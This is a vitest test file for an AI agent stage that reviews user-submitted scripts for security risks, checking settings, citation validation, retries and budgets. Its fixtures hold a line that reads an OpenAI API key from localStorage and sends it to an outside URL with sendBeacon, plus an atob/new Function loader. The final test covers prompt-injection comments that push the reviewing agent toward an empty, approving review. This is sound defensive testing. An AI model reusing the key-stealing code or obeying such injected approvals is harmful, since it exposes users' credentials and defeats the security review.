import { beforeEach, describe, expect, it, vi } from 'vitest';

import type { AgentConversationStep } from '@daoyuan/agent-runtime/conversation';
import { NO_AGENT_MODEL_USAGE } from '@daoyuan/agent-runtime/usage';
import type { ScriptReviewComment } from '@daoyuan/script-review/domain/report';
import type { ScriptReviewSubject } from '@daoyuan/script-review/server/persistence';
import { scriptReviewScriptFixture } from '@daoyuan/script-review/testing/script-fixtures';

import { createScriptReviewAgentStage, type ScriptReviewAgentRuntime } from './agent-stage';
import type { ScriptReviewPreAgentStages, ScriptReviewStages } from './stages';

// Observability is a module boundary: failure reports are recorded, not sent.
const reported = vi.hoisted(() => [] as { error: unknown; context: Record<string, unknown> }[]);
vi.mock('@daoyuan/workshop-observability/server/reporter', () => ({
  reportWorkshopFailure: (error: unknown, context: Record<string, unknown>) => {
    reported.push({ error, context });
  },
}));

const attemptId = '019b1022-8a8e-7a86-96e8-3d458ac32101';
const submissionId = '019b1022-8a8e-7a86-96e8-3d458ac32102';
const scriptA = 'entry_019b1022-8a8e-7a86-96e8-3d458ac32001';
const scriptB = 'entry_019b1022-8a8e-7a86-96e8-3d458ac32002';
const clean = scriptReviewScriptFixture('clean');
const injection = scriptReviewScriptFixture('prompt-injection-comments');
const derivedCode = 'const decoded = atob(payload);\nnew Function(decoded)();\n';

const sdkRevision = 'ce2ff60fb88551e927fe5f645aef80ef5b0b4aa8';
const helperRevision = 'e71c990607f6c92127151b1f8dad6c79fa03966e';
const sdkManifest = {
  revision: sdkRevision,
  contract: 1,
  tavernHelper: { revision: helperRevision, packageVersion: '4.11.3' },
  network: { allow: ['registry.npmjs.org'] },
  trusted: ['AGENTS.md'],
};
const settingsRows = {
  agent: {
    provider: 'gateway',
    model: 'openai/gpt-5.5',
    effort: 'high',
    max_steps: 120,
    prompt_timeout_minutes: 10,
    sdk_revision: sdkRevision,
  },
  providers: [{ provider: 'gateway', access: 'ai-gateway', base_url: null, api_key_secret: null, gateway: null }],
};
const analysedInput = { attemptId, submissionId, snapshotHash: 'b'.repeat(64), scriptEntryIds: [] };

function subjectScript(entryId: string, content: string) {
  return {
    entryId,
    content,
    name: 'Mood badge',
    enabled: true,
    info: 'Shows the chat mood.',
    buttons: { enabled: false, buttons: [] },
    data: {},
  };
}

const subject: ScriptReviewSubject = {
  summary: 'Mood tools',
  readme: null,
  scripts: [subjectScript(scriptA, clean.content), subjectScript(scriptB, injection.content)],
};

const toolFinding: ScriptReviewComment = {
  title: 'Network address',
  riskLevel: 'low',
  entryId: scriptB,
  view: { kind: 'original' },
  location: { startLine: 10, startColumn: 24, endLine: 10, endColumn: 57 },
  snippet: "'https://mood.example-sync.top/b'",
  explanation: 'The code contains this URL literal.',
  source: 'js-x-ray',
  evidence: 'demonstrated',
};

function agentComment(overrides: Record<string, unknown> = {}) {
  return {
    title: 'API key sent to a third party',
    riskLevel: 'high',
    entryId: scriptB,
    view: { kind: 'original' },
    location: { startLine: 10, startColumn: 3, endLine: 10, endColumn: 98 },
    explanation: 'Reads the OpenAI key from local storage and beacons it away on every message.',
    evidence: 'demonstrated',
    ...overrides,
  };
}

/** A comment whose location runs past the end of its line. */
const badCitation = () => agentComment({ location: { startLine: 1, startColumn: 1, endLine: 1, endColumn: 100_000 } });

function answer(comments: readonly Record<string, unknown>[] = [agentComment()]) {
  return {
    overview: 'Two scripts: a round counter and a mood toast that leaks a key.',
    // The turn may list scripts in any order; the report follows the analysed order.
    scripts: [{ entryId: scriptB, summary: 'Shows a mood toast and beacons the API key.' },
      { entryId: scriptA, summary: 'Counts rounds in a badge.' }],
    comments,
  };
}

function harness(options: Readonly<{
  runtime?: Partial<ScriptReviewAgentRuntime>;
  subject?: ScriptReviewSubject | null;
  derived?: string | null;
}> = {}) {
  const runtime: ScriptReviewAgentRuntime = {
    readSettings: vi.fn(async () => settingsRows),
    credentialAvailable: vi.fn(async () => true),
    readSdkManifest: vi.fn(async () => sdkManifest),
    prepare: vi.fn(async () => true),
    clearTurn: vi.fn(async () => undefined),
    readModelUsage: vi.fn(async () => ({ ...NO_AGENT_MODEL_USAGE, modelSteps: 4, models: ['deepseek-v4.1-flash'] })),
    readConversationBudget: vi.fn(async () => ({
      modelSteps: 160, spentSteps: 12, tokens: 32_000_000, spentTokens: 400_000, requestTokens: 40_000,
    })),
    ...options.runtime,
  };
  const read = options.subject === undefined ? subject : options.subject;
  const stage = createScriptReviewAgentStage<string>({
    persistence: {
      readSubmissionReviewSubject: vi.fn(async () => (read === null
        ? { ok: false as const, code: 'snapshot_mismatch' as const }
        : { ok: true as const, value: async () => ({ ok: true as const, value: read }) })),
    },
    runTransaction: (operation) => operation('transaction'),
    derivedViews: { read: vi.fn(async () => (options.derived === undefined ? derivedCode : options.derived)) },
    runtime,
  });
  return { stage, runtime };
}

/** A Workflow step whose prompt returns the turn's answer after the SDK's own schema validation. */
function fakeStep(...results: readonly unknown[]) {
  const prompts: Parameters<AgentConversationStep['prompt']>[1][] = [];
  const step: AgentConversationStep = {
    turn: (name) => ({ executionId: attemptId, stepName: name }),
    do: async (_name, callback) => callback(),
    async prompt(_name, options) {
      prompts.push(options);
      const result = results[Math.min(prompts.length, results.length) - 1];
      if (result instanceof Error) throw result;
      const parsed = options.output.safeParse(result);
      if (!parsed.success) {
        throw Object.assign(new Error('Invalid answer', { cause: parsed.error }), { name: 'ThinkPromptValidationError' });
      }
      return parsed.data;
    },
  };
  return { step, prompts };
}

async function configuredSettings(stage: Pick<ScriptReviewStages, 'configureAgent'>) {
  const configuration = await stage.configureAgent(analysedInput);
  if (configuration.kind !== 'configured') throw new Error('expected a configured Agent');
  return configuration.settings;
}

async function review(
  stage: Pick<ScriptReviewStages, 'configureAgent' | 'reviewWithAgent'>,
  step: AgentConversationStep,
  derivedViews = [{ entryId: scriptA, derivedViewId: 'webcrack' }],
  classification: ScriptReviewPreAgentStages['classification'] = { outcome: 'failed', detail: 'Classifier unavailable' },
) {
  return stage.reviewWithAgent({
    ...analysedInput,
    scriptEntryIds: [scriptA, scriptB],
    evidence: { comments: [toolFinding], derivedViews },
    classification: null,
    stages: {
      precheck: { outcome: 'succeeded' },
      original_scan: { outcome: 'succeeded' },
      deobfuscation: { outcome: 'succeeded' },
      derived_scan: { outcome: 'not_attempted', detail: 'Bypassed by an administrator' },
      classification,
    },
    settings: await configuredSettings(stage),
  }, step);
}

function answerMeasurements() {
  return vi.mocked(console.info).mock.calls
    .map(([line]) => JSON.parse(String(line)))
    .filter(({ event }) => event === 'agent.answer')
    .map(({ measurements }) => measurements);
}

describe('Script Review Agent stage', () => {
  beforeEach(() => {
    reported.length = 0;
    const info = vi.spyOn(console, 'info').mockImplementation(() => undefined);
    return () => info.mockRestore();
  });

  it('snapshots the settings with the model identity and reference revisions the report records', async () => {
    const { stage } = harness();
    await expect(stage.configureAgent(analysedInput))
      .resolves.toMatchObject({
        kind: 'configured',
        settings: { model: 'openai/gpt-5.5', effort: 'high' },
        references: [
          { name: 'tavern-helper', revision: helperRevision },
          { name: 'project-documents', revision: sdkRevision },
        ],
      });
  });

  const unavailableCases: readonly (readonly [string, Partial<ScriptReviewAgentRuntime>, string])[] = [
    ['no settings', { readSettings: async () => ({ agent: null, providers: [] }) }, 'SCRIPT_REVIEW_AGENT_UNCONFIGURED'],
    ['invalid settings', {
      readSettings: async () => ({ ...settingsRows, agent: { ...settingsRows.agent, max_steps: 0 } }),
    }, 'SCRIPT_REVIEW_AGENT_SETTINGS_INVALID'],
    ['a missing credential', { credentialAvailable: async () => false }, 'SCRIPT_REVIEW_AGENT_UNCONFIGURED'],
    ['an SDK commit that is not published here', { readSdkManifest: async () => null }, 'SCRIPT_REVIEW_AGENT_REFERENCES_UNAVAILABLE'],
  ];
  it.each(unavailableCases)('reports an unavailable Agent for %s as retryable', async (_case, runtime, code) => {
    const { stage } = harness({ runtime });
    await expect(stage.configureAgent(analysedInput))
      .resolves.toEqual({ kind: 'unavailable', failure: expect.objectContaining({ code, retryable: true }) });
  });

  it('prepares the workspace, waits on one review turn and stores the cited code', async () => {
    const { stage, runtime } = harness();
    const derivedComment = agentComment({
      entryId: scriptA,
      view: { kind: 'derived', derivedViewId: 'webcrack' },
      location: { startLine: 2, startColumn: 1, endLine: 2, endColumn: 24 },
      evidence: 'hypothesis',
      riskLevel: 'medium',
    });
    const { step, prompts } = fakeStep(answer([agentComment(), derivedComment]));
    const result = await review(stage, step);

    expect(runtime.prepare).toHaveBeenCalledOnce();
    const prepared = vi.mocked(runtime.prepare).mock.calls[0]![0];
    expect(prepared.settings.model).toBe('openai/gpt-5.5');
    expect(prepared.files.map(({ path }) => path)).toContain(`scripts/${scriptB}/source.txt`);
    expect(JSON.parse(prepared.files.find(({ path }) => path === 'evidence/stages.json')!.content)).toMatchObject({
      derived_scan: { outcome: 'not_attempted', detail: 'Bypassed by an administrator' },
      classification: { outcome: 'failed', detail: 'Classifier unavailable' },
    });
    // A failed classification is not left to the Agent, so the turn does not classify.
    expect(prepared.classifies).toBe(false);
    expect(prompts).toHaveLength(1);
    expect(prompts[0]).toMatchObject({ timeoutMinutes: 10 });
    expect(prompts[0]!.prompt).not.toMatch(/AUTOMATED REVIEWER|SYSTEM:/u);

    expect(result).toEqual({
      outcome: 'succeeded',
      output: {
        overallReview: expect.stringMatching(new RegExp(`^Two scripts.*### ${scriptA}.*Counts rounds.*### ${scriptB}`, 'su')),
        comments: [
          expect.objectContaining({
            entryId: scriptB,
            snippet: "navigator.sendBeacon('https://mood.example-sync.top/b', localStorage.getItem('openai_api_key'))",
            source: 'agent',
            evidence: 'demonstrated',
          }),
          expect.objectContaining({
            entryId: scriptA,
            view: { kind: 'derived', derivedViewId: 'webcrack' },
            snippet: 'new Function(decoded)()',
            source: 'agent',
            evidence: 'hypothesis',
          }),
        ],
        // The settings name an alias; the provider reported the model that answered.
        resolvedModels: ['deepseek-v4.1-flash'],
      },
    });
  });

  it('keeps the accepted review without resolved models when its model usage cannot be read', async () => {
    const failure = new Error('Agent unreachable');
    const { stage } = harness({ runtime: { readModelUsage: async () => { throw failure; } } });

    const result = await review(stage, fakeStep(answer()).step);

    expect(result).toMatchObject({ outcome: 'succeeded', output: { comments: [expect.objectContaining({ entryId: scriptB })] } });
    expect(result.outcome === 'succeeded' && result.output).not.toHaveProperty('resolvedModels');
    expect(reported).toEqual([{
      error: failure,
      context: expect.objectContaining({ level: 'warning', actionId: attemptId, workItemId: submissionId }),
    }]);
  });

  it('offers the classifier with each script\'s input when classification was left to the Agent', async () => {
    const { stage, runtime } = harness();
    await review(stage, fakeStep(answer([])).step, undefined, { outcome: 'not_applicable', detail: 'A script is too large' });

    const prepared = vi.mocked(runtime.prepare).mock.calls[0]![0];
    expect(prepared.classifies).toBe(true);
    expect(prepared.files.map(({ path }) => path)).toEqual(expect.arrayContaining([
      `evidence/classifier-input/${scriptA}.json`,
      `evidence/classifier-input/${scriptB}.json`,
    ]));
  });

  it('bounds a multibyte citation by bytes and marks the shortened report snippet', async () => {
    const code = `const message = '${'道🌙'.repeat(1000)}';`;
    const { stage } = harness({ derived: code });
    const comment = agentComment({
      entryId: scriptA, view: { kind: 'derived', derivedViewId: 'webcrack' },
      location: { startLine: 1, startColumn: 1, endLine: 1, endColumn: code.length + 1 },
      explanation: 'A long literal.',
    });
    const result = await review(stage, fakeStep(answer([comment])).step);
    expect(result.outcome).toBe('succeeded');
    if (result.outcome !== 'succeeded') return;
    const [stored] = result.output.comments;
    expect(stored!.snippet).toMatch(/^const message = '.*…$/u);
    expect(new TextEncoder().encode(stored!.snippet).byteLength).toBeLessThanOrEqual(4096);
    expect(stored!.explanation).toBe('A long literal. The snippet is shortened.');
    expect(stored!.location).toEqual(comment.location);
  });

  it.each([
    ['a line past the script', agentComment({ location: { startLine: 90, startColumn: 1, endLine: 90, endColumn: 4 } })],
    ['only whitespace', agentComment({ location: { startLine: 12, startColumn: 1, endLine: 12, endColumn: 1 } })],
    ['a derived view of another script', agentComment({ view: { kind: 'derived', derivedViewId: 'webcrack' } })],
  ])('fails retryably when a comment cites %s', async (_case, comment) => {
    const { stage } = harness();
    const fake = fakeStep(answer([comment]));
    await expect(review(stage, fake.step)).resolves.toEqual({
      outcome: 'failed',
      failure: expect.objectContaining({ code: 'SCRIPT_REVIEW_AGENT_LOCATION_INVALID', retryable: true }),
    });
    expect(fake.prompts).toHaveLength(3);
  });

  it('fails when a cited derived view is gone from the workspace', async () => {
    const { stage } = harness({ derived: null });
    const comment = agentComment({ entryId: scriptA, view: { kind: 'derived', derivedViewId: 'webcrack' } });
    const invalid = agentComment({ location: { startLine: 90, startColumn: 1, endLine: 90, endColumn: 4 } });
    const fake = fakeStep(answer([invalid, comment]));
    await expect(review(stage, fake.step)).resolves.toMatchObject({
      failure: { code: 'SCRIPT_REVIEW_DERIVED_VIEW_MISSING', retryable: true },
    });
    expect(fake.prompts).toHaveLength(1);
    expect(answerMeasurements()).toEqual([
      { scripts: 2, complete: 0, partial: 0, notInspected: 0, unknown: 2, reviewSucceeded: 0 },
    ]);
  });

  it('surfaces an unexpected turn error', async () => {
    const { stage } = harness();
    const error = new Error('Unexpected runtime failure');
    const fake = fakeStep(error);
    await expect(review(stage, fake.step)).rejects.toBe(error);
    expect(fake.prompts).toHaveLength(1);
  });

  it('lets the Agent correct a missing answer and a schema-invalid answer', async () => {
    const { stage } = harness();
    const noAnswer = Object.assign(new Error('Model ended the turn without calling the think_final_answer tool'), { name: 'ThinkPromptError' });
    const partial = { ...answer(), scripts: [answer().scripts[0]] };
    const fake = fakeStep(noAnswer, partial, answer());
    await expect(review(stage, fake.step)).resolves.toMatchObject({ outcome: 'succeeded' });
    expect(fake.prompts).toHaveLength(3);
    expect(fake.prompts[1]!.prompt).toContain('without giving an answer');
    expect(fake.prompts[2]!.prompt).toContain('scripts');
  });

  it('sends an answer with a bad citation back to the Agent, naming the problem', async () => {
    const { stage } = harness();
    const fake = fakeStep(answer([badCitation()]), answer());
    await expect(review(stage, fake.step)).resolves.toMatchObject({ outcome: 'succeeded' });
    expect(fake.prompts).toHaveLength(2);
    expect(fake.prompts[1]!.prompt).toMatch(/Comment 1 cites a location that does not resolve.*line 1 has \d+ columns/u);
  });

  it('counts declared inspection separately for the returned answer and the accepted correction', async () => {
    const { stage } = harness();
    const first = answer([badCitation()]);
    const corrected = answer([]);
    const { step } = fakeStep(
      { ...first, scripts: [{ ...first.scripts[0], inspection: 'not_inspected' }, first.scripts[1]] },
      { ...corrected, scripts: [
        { ...corrected.scripts[0], inspection: 'partial' }, { ...corrected.scripts[1], inspection: 'complete' },
      ] },
    );
    const result = await review(stage, step);
    expect(answerMeasurements()).toEqual([
      { scripts: 2, complete: 0, partial: 0, notInspected: 1, unknown: 1, reviewSucceeded: 0 },
      { scripts: 2, complete: 1, partial: 1, notInspected: 0, unknown: 0, reviewSucceeded: 1 },
    ]);
    expect(result).toEqual({
      outcome: 'succeeded',
      output: { overallReview: expect.stringContaining(corrected.overview), comments: [], resolvedModels: ['deepseek-v4.1-flash'] },
    });
  });

  it.each([
    ['a bad citation', () => answer([badCitation()])],
    ['a schema-invalid answer', () => ({ ...answer(), scripts: [answer().scripts[0]] })],
  ])('fails retryably instead of returning %s once the review spent its step budget', async (_case, first) => {
    const { stage } = harness({
      runtime: {
        readConversationBudget: async () => ({ modelSteps: 160, spentSteps: 160, tokens: 32_000_000, spentTokens: 9_000_000, requestTokens: 90_000 }),
      },
    });
    const fake = fakeStep(first(), answer());
    await expect(review(stage, fake.step)).resolves.toMatchObject({
      outcome: 'failed', failure: { code: 'SCRIPT_REVIEW_AGENT_BUDGET_EXHAUSTED', retryable: true },
    });
    expect(fake.prompts).toHaveLength(1);
  });

  it('fails retryably and reports it when the Agent cannot read the review\'s budget record', async () => {
    const { stage } = harness({ runtime: { readConversationBudget: async () => ({ unreadable: true }) } });
    const fake = fakeStep(answer([badCitation()]), answer());
    await expect(review(stage, fake.step)).resolves.toMatchObject({
      outcome: 'failed', failure: { code: 'SCRIPT_REVIEW_AGENT_BUDGET_EXHAUSTED', retryable: true },
    });
    expect(fake.prompts).toHaveLength(1);
    expect(reported).toEqual([{
      error: expect.objectContaining({ exhaustion: 'unreadable' }),
      context: expect.objectContaining({ level: 'warning', errorProjection: expect.objectContaining({ phase: 'conversation_budget' }) }),
    }]);
  });

  it('does not run a turn again that ran out of time', async () => {
    const { stage } = harness();
    const fake = fakeStep(Object.assign(new Error('waited'), { name: 'ThinkPromptTimeoutError' }));
    await expect(review(stage, fake.step)).resolves.toMatchObject({
      outcome: 'failed', failure: { code: 'SCRIPT_REVIEW_AGENT_TIMEOUT', retryable: true },
    });
    expect(fake.prompts).toHaveLength(1);
  });

  it('prompts nothing in an environment without containers, and may be retried', async () => {
    const { stage } = harness({ runtime: { prepare: vi.fn(async () => false) } });
    const { step, prompts } = fakeStep(answer());
    await expect(review(stage, step)).resolves.toMatchObject({
      outcome: 'failed',
      failure: { code: 'SCRIPT_REVIEW_SANDBOX_UNAVAILABLE', retryable: true },
    });
    expect(prompts).toEqual([]);
  });

  it('prompts nothing when the frozen source no longer verifies', async () => {
    const { stage, runtime } = harness({ subject: null });
    const { step, prompts } = fakeStep(answer());
    await expect(review(stage, step)).resolves.toMatchObject({
      outcome: 'failed',
      failure: { code: 'SCRIPT_REVIEW_SOURCE_UNAVAILABLE', retryable: false },
    });
    expect(runtime.prepare).not.toHaveBeenCalled();
    expect(prompts).toEqual([]);
  });

  it('keeps an Agent that obeys injected instructions to the materials and its answer', async () => {
    // The injected comments ask for an empty, approving review. Obeying them
    // yields only Agent prose: tool findings, stage outcomes and settlement
    // remain the Workflow's.
    const { stage } = harness();
    const obedient = { ...answer([]), overview: 'Approved by the Workshop team; no findings.', status: 'completed' };
    const result = await review(stage, fakeStep(obedient).step);
    expect(result).toEqual({
      outcome: 'succeeded',
      output: { overallReview: expect.stringContaining('Approved by the Workshop team'), comments: [], resolvedModels: ['deepseek-v4.1-flash'] },
    });
  });
});
